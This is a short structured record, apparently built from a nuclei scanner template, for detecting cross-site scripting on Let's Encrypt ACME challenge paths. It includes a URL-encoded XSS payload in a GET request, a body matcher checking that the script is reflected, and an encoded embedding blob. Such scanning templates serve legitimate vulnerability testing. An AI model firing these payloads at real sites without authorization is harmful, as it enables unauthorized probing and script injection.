# Slot: 7ed6f6bb115eeaf3
## Domain
security/nuclei/high

## Invariant
Let's Encrypt - Cross-Site Scripting

## Context
tags: xss, acme, vuln
cwe: CWE-80
provenance: nuclei-templates/http/vulnerabilities/other/acme-xss.yaml

## Actions
- mimic:http_request method=GET paths=['{{BaseURL}}/.well-known/acme-challenge/%3C%3fxml%20version=%221.0%22%3f%3E%3Cx:script%20xmlns:x=%22http://www.w3.org/1999/xhtml%22%3Ealert%28document.domain%26%23x29%3B%3C/x:script%3E']

## Gate
- word part=body values=['<?xml version="1.0"?><x:script xmlns:x="http://www.w3.org/1999/xhtml">alert(document.domain)</x:script>'] cond=or
- word part=body values=['/xml', '/html'] cond=or

## Embedding
6fTt/A0C8wXt/QbxBwwZAPUe+wkWCQjq5ggL7enP+vr6/woH8/sGEgAB9QP96P4D+QQZFPQJAvURCPQD/B/QIwwb+vP19wMK9R4IFAbw9/oA9/0C/QAFFRYB7+0UCe/2Dwnvf/MMB+8L9PbmCQYHABHnB/D3AgcKAvEMAgcGABn4Efb8CgP2CAP6EfIA/gHwARH5E/n2Dhb1/OwEEfD4+wX5+zkJzgkQAvLy9QLo+vkGAQIQ7eTnHf38AQT2B/f77gD7DQb+AuwdHPcG8QgG5AgH/QYH+e39BBcSCOT954ny9fsI8wT2AAccDPXm+f0R8AUT7u4A8wT7MQwIAQQAHt0DCQQbFgL39v7gEPro/An4Bgb+DwAE+f0MBw4G9+4O9/r4Ef8CIP4F+xLu9/ITCA4P9/8X8AgNC/nx6wAN/p/5DgLz9h/f5hYHEvv4/goa8O4KAQU3FPoT8xUXB/cB+P0BCgT5BAH0AO36++gSChv2/gPx/hAUBvb8CA4A/QT4

## Metadata
- source: marked
- severity: high
